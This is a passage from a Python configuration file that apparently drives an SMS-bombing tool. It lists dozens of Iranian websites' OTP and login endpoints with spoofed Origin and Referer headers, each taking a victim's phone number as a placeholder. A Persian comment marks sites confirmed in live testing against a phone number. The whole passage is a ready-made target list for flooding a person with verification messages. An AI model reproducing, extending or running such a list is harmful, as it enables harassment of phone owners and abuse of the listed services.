                payload={"phoneNumber": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "football360",
        "name": "فوتبال۳۶۰",
        "remote": "Football360",
        "sms": [
            req("POST", "https://football360.ir/api/auth/verify-phone/",
                {**JSON, "Origin": "https://football360.ir",
                 "Referer": "https://football360.ir/"},
                payload={"phone_number": "{intl}"}),
        ],
        "call": [],
    },
    {
        "id": "khodro45",
        "name": "خودرو۴۵",
        "remote": "Khodro45",
        "sms": [
            req("POST", "https://khodro45.com/api/v1/customers/otp/",
                {**JSON, "Origin": "https://khodro45.com",
                 "Referer": "https://khodro45.com/"},
                payload={"mobile": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "pateh",
        "name": "پاته",
        "remote": "Pateh",
        "sms": [
            req("POST", "https://api.pateh.com/api/v1/LoginOrRegister",
                {**JSON, "Origin": "https://pateh.com",
                 "Referer": "https://pateh.com/"},
                payload={"mobile": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "ketabchi",
        "name": "کتابچی",
        "remote": "Ketabchi",
        "sms": [
            req("POST",
                "https://ketabchi.com/api/v1/auth/requestVerificationCode",
                {**JSON, "Origin": "https://ketabchi.com",
                 "Referer": "https://ketabchi.com/"},
                payload={"auth": {"phoneNumber": "{local}"}}),
        ],
        "call": [],
    },
    {
        "id": "rayanertebat",
        "name": "رایان ارتباط",
        "remote": "RayanErtebat",
        "sms": [
            req("POST", "https://pay.rayanertebat.ir/api/User/Otp",
                {**JSON, "Origin": "https://rayanertebat.ir",
                 "Referer": "https://rayanertebat.ir/"},
                payload={"mobileNo": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "bimito",
        "name": "بیمیتو",
        "remote": "Bimito",
        "sms": [
            req("POST",
                "https://bimito.com/api/vehicleorder/v2/app/auth/"
                "login-with-verify-code",
                {**JSON, "Origin": "https://bimito.com",
                 "Referer": "https://bimito.com/"},
                payload={"phoneNumber": "{local}", "isResend": False}),
        ],
        "call": [],
    },
    {
        "id": "delino",
        "name": "دلینو",
        "remote": "Delino",
        "sms": [
            req("POST", "https://www.delino.com/user/register",
                {**JSON, "Origin": "https://www.delino.com",
                 "Referer": "https://www.delino.com/"},
                payload={"mobile": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "kafegheymat",
        "name": "کافه قیمت",
        "remote": "Kafegheymat",
        "sms": [
            req("POST", "https://kafegheymat.com/shop/getLoginSms",
                {**FORM, "Origin": "https://kafegheymat.com",
                 "Referer": "https://kafegheymat.com/"},
                data={"phone": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "3tex",
        "name": "تری‌تکس",
        "remote": "3tex",
        "sms": [
            req("POST", "https://3tex.io/api/1/users/validation/mobile",
                {**JSON, "Origin": "https://3tex.io",
                 "Referer": "https://3tex.io/"},
                payload={"receptorPhone": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "deniizshop",
        "name": "دنییز شاپ",
        "remote": "DeniizShop",
        "sms": [
            req("POST",
                "https://deniizshop.com/api/v1/sessions/login_request",
                {**JSON, "Origin": "https://deniizshop.com",
                 "Referer": "https://deniizshop.com/"},
                payload={"mobile_number": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "wideapp",
        "name": "واید اپ",
        "remote": "WideApp",
        "sms": [
            req("POST", "https://agent.wide-app.ir/auth/token",
                {**JSON, "Origin": "https://wide-app.ir",
                 "Referer": "https://wide-app.ir/"},
                payload={"grant_type": "otp",
                         "client_id": "62b30c4af53e3b0cf100a4a0",
                         "phone": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "chamedoon",
        "name": "چمدون",
        "remote": "Chamedoon",
        "sms": [
            req("POST",
                "https://chamedoon.com/api/v1/membership/guest/"
                "request_mobile_verification",
                {**JSON, "Origin": "https://chamedoon.com",
                 "Referer": "https://chamedoon.com/"},
                payload={"mobile": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "kilid",
        "name": "کلید",
        "remote": "Kilid",
        "sms": [
            req("POST",
                "https://server.kilid.com/global_auth_api/v1.0/authenticate/"
                "login/realm/otp/start?realm=PORTAL",
                {**JSON, "Origin": "https://kilid.com",
                 "Referer": "https://kilid.com/"},
                payload={"mobile": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "raybit",
        "name": "ری‌بیت",
        "remote": "Raybit",
        "sms": [
            req("POST",
                "https://api.raybit.net:3111/api/v1/authentication/"
                "register/mobile",
                {**JSON, "Origin": "https://raybit.net",
                 "Referer": "https://raybit.net/"},
                payload={"mobile": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "farvi",
        "name": "فروی",
        "remote": "FarviShop",
        "sms": [
            req("POST", "https://farvi.shop/api/v1/sessions/login_request",
                {**JSON, "Origin": "https://farvi.shop",
                 "Referer": "https://farvi.shop/"},
                payload={"mobile_phone": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "a4baz",
        "name": "آ۴باز",
        "remote": "a4baz",
        "sms": [
            req("POST", "https://a4baz.com/api/web/login",
                {**JSON, "Origin": "https://a4baz.com",
                 "Referer": "https://a4baz.com/"},
                payload={"cellphone": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "anargift",
        "name": "انارگیفت",
        "remote": "AnarGift",
        "sms": [
            req("POST", "https://api.anargift.com/api/people/auth",
                {**JSON, "Origin": "https://anargift.com",
                 "Referer": "https://anargift.com/"},
                payload={"user": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "hyperjan",
        "name": "هایپرژان",
        "remote": "HyperJan",
        "sms": [
            req("POST", "https://shop.hyperjan.ir/api/users/manage",
                {**JSON, "Origin": "https://hyperjan.ir",
                 "Referer": "https://hyperjan.ir/"},
                payload={"mobile": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "hiword",
        "name": "های‌ورد",
        "remote": "HiWord",
        "sms": [
            req("POST", "https://hiword.ir/wp-json/otp-login/v1/login",
                {**JSON, "Origin": "https://hiword.ir",
                 "Referer": "https://hiword.ir/"},
                payload={"identifier": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "tikban",
        "name": "تیکبان",
        "remote": "Tikban",
        "sms": [
            req("POST", "https://tikban.com/Account/LoginAndRegister",
                {**JSON, "Origin": "https://tikban.com",
                 "Referer": "https://tikban.com/"},
                payload={"cellPhone": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "dicardo",
        "name": "دیکاردو",
        "remote": "Dicardo",
        "sms": [
            req("POST", "https://dicardo.com/main/sendsms",
                {**JSON, "Origin": "https://dicardo.com",
                 "Referer": "https://dicardo.com/"},
                payload={"phone": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "rojashop",
        "name": "رژشاپ",
        "remote": "RojaShop",
        "sms": [
            req("POST", "https://rojashop.com/api/auth/sendOtp",
                {**JSON, "Origin": "https://rojashop.com",
                 "Referer": "https://rojashop.com/"},
                payload={"mobile": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "virgool",
        "name": "ویرگول",
        "remote": "Virgool",
        "sms": [
            req("POST", "https://virgool.io/api/v1.4/auth/verify",
                {**JSON, "Origin": "https://virgool.io",
                 "Referer": "https://virgool.io/"},
                payload={"method": "phone", "identifier": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "timcheh",
        "name": "تیمچه",
        "remote": "Timcheh",
        "sms": [
            req("POST", "https://api.timcheh.com/auth/otp/send",
                {**JSON, "Origin": "https://timcheh.com",
                 "Referer": "https://timcheh.com/"},
                payload={"mobile": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "daal",
        "name": "دال",
        "remote": "Daal",
        "sms": [
            req("POST",
                "https://daal.co/api/authentication/login-register/method/"
                "phone-otp/user-role/customer/verify-request",
                {**JSON, "Origin": "https://daal.co",
                 "Referer": "https://daal.co/"},
                payload={"phone": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "zigap",
        "name": "زیگپ",
        "remote": "Zigap",
        "sms": [
            req("POST",
                "https://zigap.smilinno-dev.com/api/v1.6/authenticate/sendotp",
                {**JSON, "Origin": "https://zigap.ir",
                 "Referer": "https://zigap.ir/"},
                payload={"phoneNumber": "{intl}"}),
        ],
        "call": [],
    },
    {
        "id": "mootanroo",
        "name": "موتان‌رو",
        "remote": "Mootanroo",
        "sms": [
            req("POST", "https://api.mootanroo.com/api/v3/auth/send-otp",
                {**JSON, "Origin": "https://mootanroo.com",
                 "Referer": "https://mootanroo.com/"},
                payload={"PhoneNumber": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "tebinja",
        "name": "تبینجا",
        "remote": "Tebinja",
        "sms": [
            req("POST", "https://www.tebinja.com/api/v1/users",
                {**JSON, "Origin": "https://www.tebinja.com",
                 "Referer": "https://www.tebinja.com/"},
                payload={"username": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "dosma",
        "name": "دسما",
        "remote": "Dosma",
        "sms": [
            req("POST", "https://app.dosma.ir/api/v1/account/send-otp/",
                {**JSON, "Origin": "https://dosma.ir",
                 "Referer": "https://dosma.ir/"},
                payload={"mobile": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "wisgoon",
        "name": "ویسگون",
        "remote": "Wisgoon",
        "sms": [
            req("POST", "https://gateway.wisgoon.com/api/v1/auth/login/",
                {**JSON, "Origin": "https://wisgoon.com",
                 "Referer": "https://wisgoon.com/"},
                payload={"phone": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "iranicard",
        "name": "ایرانیکارت",
        "remote": "Iranicard",
        "sms": [
            req("POST", "https://api.iranicard.ir/api/v1/register",
                {**FORM, "Origin": "https://iranicard.ir",
                 "Referer": "https://iranicard.ir/"},
                data={"mobile": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "cinematicket",
        "name": "سینما تیکت",
        "remote": "Cinematicket",
        "sms": [
            req("POST", "https://cinematicket.org/api/v1/users/signup",
                {**JSON, "Origin": "https://cinematicket.org",
                 "Referer": "https://cinematicket.org/"},
                payload={"phone_number": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "melix",
        "name": "ملیکس",
        "remote": "Melix",
        "sms": [
            req("POST", "https://melix.shop/site/api/v1/user/otp",
                {**JSON, "Origin": "https://melix.shop",
                 "Referer": "https://melix.shop/"},
                payload={"mobile": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "safiran",
        "name": "سافران",
        "remote": "Safiran",
        "sms": [
            req("POST", "https://safiran.shop/login",
                {**JSON, "Origin": "https://safiran.shop",
                 "Referer": "https://safiran.shop/"},
                payload={"mobile": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "dastkhat",
        "name": "دست‌خط",
        "remote": "Dastakht",
        "sms": [
            req("POST", "https://dastkhat-isad.ir/api/v1/user/store",
                {**JSON, "Origin": "https://dastkhat-isad.ir",
                 "Referer": "https://dastkhat-isad.ir/"},
                payload={"mobile": "{intl}", "countryCode": 98,
                         "device_os": 2}),
        ],
        "call": [],
    },
    {
        "id": "arshiyan",
        "name": "ارشیان",
        "remote": "Arshian",
        "sms": [
            req("POST", "https://api.arshiyan.com/send_code",
                {**JSON, "Origin": "https://arshiyan.com",
                 "Referer": "https://arshiyan.com/"},
                payload={"country_code": "98", "phone_number": "{intl}"}),
        ],
        "call": [],
    },
    {
        "id": "topnoor",
        "name": "تاپ‌نور",
        "remote": "Topnoor",
        "sms": [
            req("POST", "https://backend.topnoor.ir/web/v1/user/otp",
                {**JSON, "Origin": "https://topnoor.ir",
                 "Referer": "https://topnoor.ir/"},
                payload={"mobile": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "alinance",
        "name": "الیننس",
        "remote": "Alinance",
        "sms": [
            req("POST",
                "https://api.alinance.com/user/register/mobile/send/",
                {**JSON, "Origin": "https://alinance.com",
                 "Referer": "https://alinance.com/"},
                payload={"phone_number": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "ehteraman",
        "name": "اعتبارمان",
        "remote": "Ehteraman",
        "sms": [
            req("POST", "https://api.ehteraman.com/api/request/otp",
                {**JSON, "Origin": "https://ehteraman.com",
                 "Referer": "https://ehteraman.com/"},
                payload={"mobile": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "mci",
        "name": "همراه اول",
        "remote": "MCI Shop",
        "sms": [
            req("POST", "https://api-ebcom.mci.ir/services/auth/v1.0/otp",
                {**JSON, "Origin": "https://mci.ir",
                 "Referer": "https://mci.ir/"},
                payload={"msisdn": "{intl}"}),
        ],
        "call": [],
    },
    {
        "id": "hbbs",
        "name": "همراه‌بورس",
        "remote": "Hamrahbours",
        "sms": [
            req("POST", "https://api.hbbs.ir/authentication/SendCode",
                {**JSON, "Origin": "https://hbbs.ir",
                 "Referer": "https://hbbs.ir/"},
                payload={"MobileNumber": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "homtick",
        "name": "هومتیک",
        "remote": "Homtick",
        "sms": [
            req("POST", "https://auth.homtick.com/api/V1/User/GetVerifyCode",
                {**JSON, "Origin": "https://homtick.com",
                 "Referer": "https://homtick.com/"},
                payload={"mobileOrEmail": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "iranamlaak",
        "name": "ایران املاک",
        "remote": "Iranamlaak",
        "sms": [
            req("POST",
                "https://api.iranamlaak.net/authenticate/send/otp/to/mobile/"
                "via/sms",
                {**JSON, "Origin": "https://iranamlaak.net",
                 "Referer": "https://iranamlaak.net/"},
                payload={"AgencyMobile": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "kcd",
        "name": "کی‌سی‌دی",
        "remote": "Karchidari",
        "sms": [
            req("POST", "https://api.kcd.app/api/v1/auth/login",
                {**JSON, "Origin": "https://kcd.app",
                 "Referer": "https://kcd.app/"},
                payload={"mobile": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "mazoo",
        "name": "مازو",
        "remote": "Mazoo",
        "sms": [
            req("POST", "https://mazoocandle.ir/login",
                {**JSON, "Origin": "https://mazoocandle.ir",
                 "Referer": "https://mazoocandle.ir/"},
                payload={"phone": "{intl}"}),
        ],
        "call": [],
    },
    {
        "id": "paymishe",
        "name": "پی‌میشه",
        "remote": "Paymishe",
        "sms": [
            req("POST", "https://api.paymishe.com/api/v1/otp/registerOrLogin",
                {**JSON, "Origin": "https://paymishe.com",
                 "Referer": "https://paymishe.com/"},
                payload={"mobile": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "podro",
        "name": "پادرو",
        "remote": "Podro",
        "sms": [
            req("POST", "https://api.pod.ir/api/v1/otp/registerOrLogin",
                {**JSON, "Origin": "https://pod.ir",
                 "Referer": "https://pod.ir/"},
                payload={"mobile": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "kavirmotor",
        "name": "کویر موتور",
        "remote": "KavirMotor",
        "sms": [
            req("POST", "https://kavirmotor.com/sms/send",
                {**JSON, "Origin": "https://kavirmotor.com",
                 "Referer": "https://kavirmotor.com/"},
                payload={"phoneNumber": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "badparak",
        "name": "بادپاراک",
        "remote": "Badparak",
        "sms": [
            req("POST",
                "https://badparak.com/register/request_verification_code",
                {**JSON, "Origin": "https://badparak.com",
                 "Referer": "https://badparak.com/"},
                payload={"mobile": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "hermeskala",
        "name": "هرمس‌کالا",
        "remote": "HermesKala",
        "sms": [
            req("POST", "https://hermeskala.com//login/send_vcode",
                {**JSON, "Origin": "https://hermeskala.com",
                 "Referer": "https://hermeskala.com/"},
                payload={"mobile_number": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "elinor",
        "name": "الینور",
        "remote": "ElinorBoutique",
        "sms": [
            req("POST",
                "https://api.elinorboutique.com/v1/customer/register-login",
                {**JSON, "Origin": "https://elinorboutique.com",
                 "Referer": "https://elinorboutique.com/"},
                payload={"mobile": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "atlasmode",
        "name": "اطلس مد",
        "remote": "AtlasMode",
        "sms": [
            req("POST",
                "https://api.atlasmode.ir/v1/customer/register-login"
                "?version=new2",
                {**JSON, "Origin": "https://atlasmode.ir",
                 "Referer": "https://atlasmode.ir/"},
                payload={"mobile": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "pooshakshoniz",
        "name": "پوشاک شونیز",
        "remote": "PooshakShoniz",
        "sms": [
            req("POST",
                "https://api.pooshakshoniz.com/v1/customer/register-login"
                "?version=new1",
                {**JSON, "Origin": "https://pooshakshoniz.com",
                 "Referer": "https://pooshakshoniz.com/"},
                payload={"mobile": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "benedito",
        "name": "بندیتو",
        "remote": "Benedito",
        "sms": [
            req("POST",
                "https://api.benedito.ir/v1/customer/register-login"
                "?version=new1",
                {**JSON, "Origin": "https://benedito.ir",
                 "Referer": "https://benedito.ir/"},
                payload={"mobile": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "rubeston",
        "name": "روبیستون",
        "remote": "Rubeston",
        "sms": [
            req("POST",
                "https://www.rubeston.com/api/customers/login-register",
                {**JSON, "Origin": "https://www.rubeston.com",
                 "Referer": "https://www.rubeston.com/"},
                payload={"mobile": "{local}", "step": "1"}),
        ],
        "call": [],
    },
    {
        "id": "paaakar",
        "name": "پاکار",
        "remote": "Paaakar",
        "sms": [
            req("POST",
                "https://api.paaakar.com/v1/customer/register-login"
                "?version=new1",
                {**JSON, "Origin": "https://paaakar.com",
                 "Referer": "https://paaakar.com/"},
                payload={"mobile": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "tamimpishro",
        "name": "تمیم پیشرو",
        "remote": "TamimPishro",
        "sms": [
            req("POST",
                "https://www.tamimpishro.com/site/api/v1/user/otp",
                {**JSON, "Origin": "https://www.tamimpishro.com",
                 "Referer": "https://www.tamimpishro.com/"},
                payload={"mobile": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "fafait",
        "name": "فافا",
        "remote": "Fafait",
        "sms": [
            req("POST", "https://api2.fafait.net/oauth/check-user",
                {**JSON, "Origin": "https://fafait.net",
                 "Referer": "https://fafait.net/"},
                payload={"id": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "telewebion",
        "name": "تلوبیون",
        "remote": "Telewebion",
        "sms": [
            req("POST",
                "https://gateway.telewebion.com/shenaseh/api/v2/auth/step-one",
                {**JSON, "Origin": "https://telewebion.com",
                 "Referer": "https://telewebion.com/"},
                payload={"code": "98", "phone": "{intl}",
                         "smsStatus": "default"}),
        ],
        "call": [],
    },
    {
        "id": "caropex",
        "name": "کاروپکس",
        "remote": "Caropex",
        "sms": [
            req("POST", "https://caropex.com/api/v1/user/login",
                {**JSON, "Origin": "https://caropex.com",
                 "Referer": "https://caropex.com/"},
                payload={"mobile": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "dalfak",
        "name": "دالفک",
        "remote": "Dalfak",
        "sms": [
            req("POST",
                "https://www.dalfak.com/api/auth/sendVerificationCode",
                {**JSON, "Origin": "https://www.dalfak.com",
                 "Referer": "https://www.dalfak.com/"},
                payload={"type": 1, "value": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "techsiro",
        "name": "تک‌سیرو",
        "remote": "TechSiro",
        "sms": [
            req("POST", "https://techsiro.com/send-otp",
                {**JSON, "Origin": "https://techsiro.com",
                 "Referer": "https://techsiro.com/"},
                payload={"mobile": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "mobogift",
        "name": "موبوگیفت",
        "remote": "MoboGift",
        "sms": [
            req("POST", "https://mobogift.com/signin",
                {**JSON, "Origin": "https://mobogift.com",
                 "Referer": "https://mobogift.com/"},
                payload={"username": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "irantic",
        "name": "ایرانتیک",
        "remote": "IranTic",
        "sms": [
            req("POST", "https://www.irantic.com/api/login/request",
                {**JSON, "Origin": "https://www.irantic.com",
                 "Referer": "https://www.irantic.com/"},
                payload={"mobile": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "delino_rest",
        "name": "دلینو رستوران",
        "remote": "Delino Restaurant",
        "sms": [
            req("POST", "https://restaurant.delino.com/user/register",
                {**JSON, "Origin": "https://restaurant.delino.com",
                 "Referer": "https://restaurant.delino.com/"},
                payload={"username": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "dadhesab",
        "name": "دادحساب",
        "remote": "Dadhesab",
        "sms": [
            req("POST", "https://api.dadhesab.ir/user/entry",
                {**JSON, "Origin": "https://dadhesab.ir",
                 "Referer": "https://dadhesab.ir/"},
                payload={"username": "{local}"}),
            req("POST", "https://api.dadhesab.ir/user/login",
                {**JSON, "Origin": "https://dadhesab.ir",
                 "Referer": "https://dadhesab.ir/"},
                payload={"username": "{local}",
                         "deviceInfo": {"userAgent": "{ua}"},
                         "appVersion": "10.4.5",
                         "appFlavor": "webapp"}),
        ],
        "call": [],
    },
    {
        "id": "watchonline",
        "name": "واچ آنلاین",
        "remote": "WatchOnline",
        "sms": [
            req("POST", "https://api.watchonline.shop/api/v1/otp/request",
                {**JSON, "Origin": "https://watchonline.shop",
                 "Referer": "https://watchonline.shop/"},
                payload={"mobile": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "digify",
        "name": "دیجیفای",
        "remote": "Digify",
        "sms": [
            req("POST", "https://apollo.digify.shop/graphql",
                {**JSON, "Origin": "https://digify.shop",
                 "Referer": "https://digify.shop/"},
                payload={
                    "operationName": "Mutation",
                    "variables": {"content": {"phone_number": "{local}"}},
                    "query": "mutation Mutation($content: "
                             "MerchantRegisterOTPSendContent) "
                             "{ merchantRegister { otpSend(content: $content) "
                             "__typename } }",
                }),
        ],
        "call": [],
    },
    {
        "id": "eaccount",
        "name": "ای‌اکانت",
        "remote": "Eaccount",
        "sms": [
            req("POST", "https://eaccount.ir/api/v1/sessions/login_request",
                {**JSON, "Origin": "https://eaccount.ir",
                 "Referer": "https://eaccount.ir/"},
                payload={"mobile_phone": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "mydigipay",
        "name": "دیجی‌پی",
        "remote": "MyDigiPay",
        "sms": [
            req("POST",
                "https://app.mydigipay.com/digipay/api/users/send-sms",
                {**JSON, "Origin": "https://mydigipay.com",
                 "Referer": "https://mydigipay.com/"},
                payload={"cellNumber": "{local}",
                         "device": {"deviceId": "{uuid}",
                                    "deviceModel": "WEB_BROWSER",
                                    "deviceAPI": "WEB_BROWSER",
                                    "osName": "WEB",
                                    "appVersion": "3.4.3"}}),
        ],
        "call": [],
    },
    {
        "id": "refahtea",
        "name": "رفاه تی",
        "remote": "RefahTea",
        "sms": [
            req("POST", "https://refahtea.ir/wp-admin/admin-ajax.php",
                {**FORM, "Origin": "https://refahtea.ir",
                 "Referer": "https://refahtea.ir/"},
                data={"mobile": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "snappshop",
        "name": "اسنپ‌شاپ",
        "remote": "SnappShop",
        "sms": [
            req("POST", "https://apix.snappshop.co/auth/v1/pre-login",
                {**JSON, "Origin": "https://snappshop.co",
                 "Referer": "https://snappshop.co/"},
                payload={"mobile": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "nikanbike",
        "name": "نیکان‌بایک",
        "remote": "NikanBike",
        "sms": [
            req("POST", "https://nikanbike.com/",
                {**FORM, "Origin": "https://nikanbike.com",
                 "Referer": "https://nikanbike.com/"},
                data={"controller": "authentication", "fc": "module",
                      "module": "iverify", "phone_mobile": "{local}",
                      "SubmitCheck": ""}),
        ],
        "call": [],
    },
    {
        "id": "ickala",
        "name": "آی‌کالا",
        "remote": "iCkala",
        "sms": [
            req("POST", "https://ickala.com/",
                {**FORM, "Origin": "https://ickala.com",
                 "Referer": "https://ickala.com/"},
                data={"controller": "SendSMS", "fc": "module",
                      "module": "loginbymobile", "SubmitSmsSend": "1",
                      "ajax": "true", "otp_mobile_num": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "shad",
        "name": "شاد",
        "remote": "Shad",
        "sms": [
            req("POST", "https://shadmessenger12.iranlms.ir/",
                {**JSON, "Origin": "https://shad.ir",
                 "Referer": "https://shad.ir/"},
                payload={"api_version": "3", "method": "sendCode",
                         "data": {"phone_number": "098{cc}",
                                  "send_type": "SMS"}}),
        ],
        "call": [],
    },
    {
        "id": "rubika",
        "name": "روبیکا",
        "remote": "Rubika",
        "sms": [
            req("POST", "https://messengerg2c4.iranlms.ir/",
                {**JSON, "Origin": "https://rubika.ir",
                 "Referer": "https://rubika.ir/"},
                payload={"api_version": "3", "method": "sendCode",
                         "data": {"phone_number": "{intl}",
                                  "send_type": "SMS"}}),
        ],
        "call": [],
    },
    # --- سایت‌هایی که در تست زنده (شمارهٔ ۰۹۱۲۳۴۵۷۸۶) جواب ۲xx بدون خطا دادند ---
    {
        "id": "shimashoes",
        "name": "شیما شوز",
        "remote": "ShimaShoes",
        "sms": [
            req("POST", "https://shimashoes.com/api/customer/member/register/",
                {**FORM, "Origin": "https://shimashoes.com",
                 "Referer": "https://shimashoes.com/"},
                data={"email": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "kanoonbook",
        "name": "کانون کتاب",
        "remote": "KanoonBook",
        "sms": [
            req("POST", "https://www.kanoonbook.ir/store/customer_otp",
                {**FORM, "Origin": "https://www.kanoonbook.ir",
                 "Referer": "https://www.kanoonbook.ir/"},
                data={"customer_username": "{intl}",
                      "task": "customer_phone"}),
        ],
        "call": [],
    },
    {
        "id": "primashop",
        "name": "پریما شاپ",
        "remote": "PrimaShop",
        "sms": [
            req("POST", "https://primashop.ir/index.php"
                "?route=extension/module/websky_otp/send_code",
                {**FORM, "X-Requested-With": "XMLHttpRequest",
                 "Origin": "https://primashop.ir",
                 "Referer": "https://primashop.ir/"},
                data={"telephone": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "electrastore",
        "name": "الکترا استور",
        "remote": "ElectraStore",
        "sms": [
            req("POST", "https://electrastore.ir/index.php"
                "?route=extension/module/websky_otp/send_code",
                {**FORM, "X-Requested-With": "XMLHttpRequest",
                 "Origin": "https://electrastore.ir",
                 "Referer": "https://electrastore.ir/"},
                data={"telephone": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "noavarpub",
        "name": "نوآور",
        "remote": "NoavarPub",
        "sms": [
            req("POST", "https://noavarpub.com/logins/login.php",
                {**FORM, "Origin": "https://noavarpub.com",
                 "Referer": "https://noavarpub.com/"},
                data={"phone": "{local}", "submit": "123"}),
        ],
        "call": [],
    },
    {
        "id": "cheshmandazketab",
        "name": "چشم‌انداز کتاب",
        "remote": "CheshmandazKetab",
        "sms": [
            req("POST", "https://www.cheshmandazketab.ir/Register",
                {**FORM, "Origin": "https://www.cheshmandazketab.ir",
                 "Referer": "https://www.cheshmandazketab.ir/"},
                data={"phone": "{local}", "login": "1"}),
        ],
        "call": [],
    },
    {
        "id": "adinehbook",
        "name": "آدینه بوک",
        "remote": "AdinehBook",
        "sms": [
            req("POST", "https://www.adinehbook.com/gp/flex/sign-in.html",
                {**FORM, "Origin": "https://www.adinehbook.com",
                 "Referer": "https://www.adinehbook.com/"},
                data={"action": "sign",
                      "phone_cell_or_email": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "sibche",
        "name": "سیبچه",
        "remote": "Sibche",
        "sms": [
            req("POST", "https://sibche.com/api/proxy"
                "?path=%2Fprofile%2FsendCode",
                {**JSON, "spec-g": "", "Origin": "https://sibche.com",
                 "Referer": "https://sibche.com/"},
                payload={"mobile": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "e_estekhdam",
        "name": "ای‌استخدام",
        "remote": "E-Estekhdam",
        "sms": [
            req("POST", "https://www.e-estekhdam.com/panel/users"
                "/authenticate/login_getPin",
                {"Content-Type": "application/x-www-form-urlencoded; charset=UTF-8",
                 "X-Requested-With": "XMLHttpRequest",
                 "Accept": "application/json, text/javascript, */*; q=0.01",
                 "Origin": "https://www.e-estekhdam.com",
                 "Referer": "https://www.e-estekhdam.com/"},
                data={"step": "login_sendSms", "mobile": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "modiseh",
        "name": "مدیسه",
        "remote": "Modiseh",
        "sms": [
            req("POST",
                "https://www.modiseh.com/backend/v2/public/customer/login",
                {**JSON, "Origin": "https://www.modiseh.com",
                 "Referer": "https://www.modiseh.com/"},
                payload={"mobile": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "soroush",
        "name": "سروش",
        "remote": "Soroush",
        "sms": [
            req("GET", "https://api.soroush.app/soroush/api/v1/auth/login"
                "/get-otp?phone_number={local}",
                {"Accept": "application/json",
                 "Accept-Language": "fa,en-US;q=0.7",
                 "Origin": "https://web.soroush.app",
                 "Referer": "https://web.soroush.app/"}),
        ],
        "call": [],
    },
    {
        "id": "eghamat24",
        "name": "اقامت ۲۴",
        "remote": "Eghamat24",
        "sms": [
            req("POST", "https://www.eghamat24.com/user/v2/send-otp",
                {**JSON, "X-From-Context": "true",
                 "Origin": "https://www.eghamat24.com",
                 "Referer": "https://www.eghamat24.com/"},
                payload={"username": "{local}"}),
        ],
        "call": [],
    },
    {
        "id": "okcs",
        "name": "افق کوروش",
        "remote": "Okcs",
        "sms": [
            req("POST", "https://api.app.okcs.com/auth/v1/init",
                {**JSON, "Origin": "https://app.okcs.com",
                 "Referer": "https://app.okcs.com/"},
                payload={"cellphone": "+98{cc}", "audience": "CLUB"}),
        ],
        "call": [],
    },
    {
        "id": "basalam",
        "name": "باسلام",
        "remote": "BaSalam",
        "sms": [
            req("POST",
                "https://services.basalam.com/web/v1/auth/captcha/otp-request",
                {**JSON,
                 "Accept-Language": "fa-IR,fa;q=0.9",
                 "Origin": "https://basalam.com",
                 "Referer": "https://basalam.com/accounts/login",
                 "X-Client-Info": '{"version":"4.23.3",'
                 '"project":"charsou","platform":"web",'
                 '"name":"web.public",'
                 '"deviceId":"3f1a1c56-7c1e-4b1a-9a1f-2d1c1b1a1c56",'
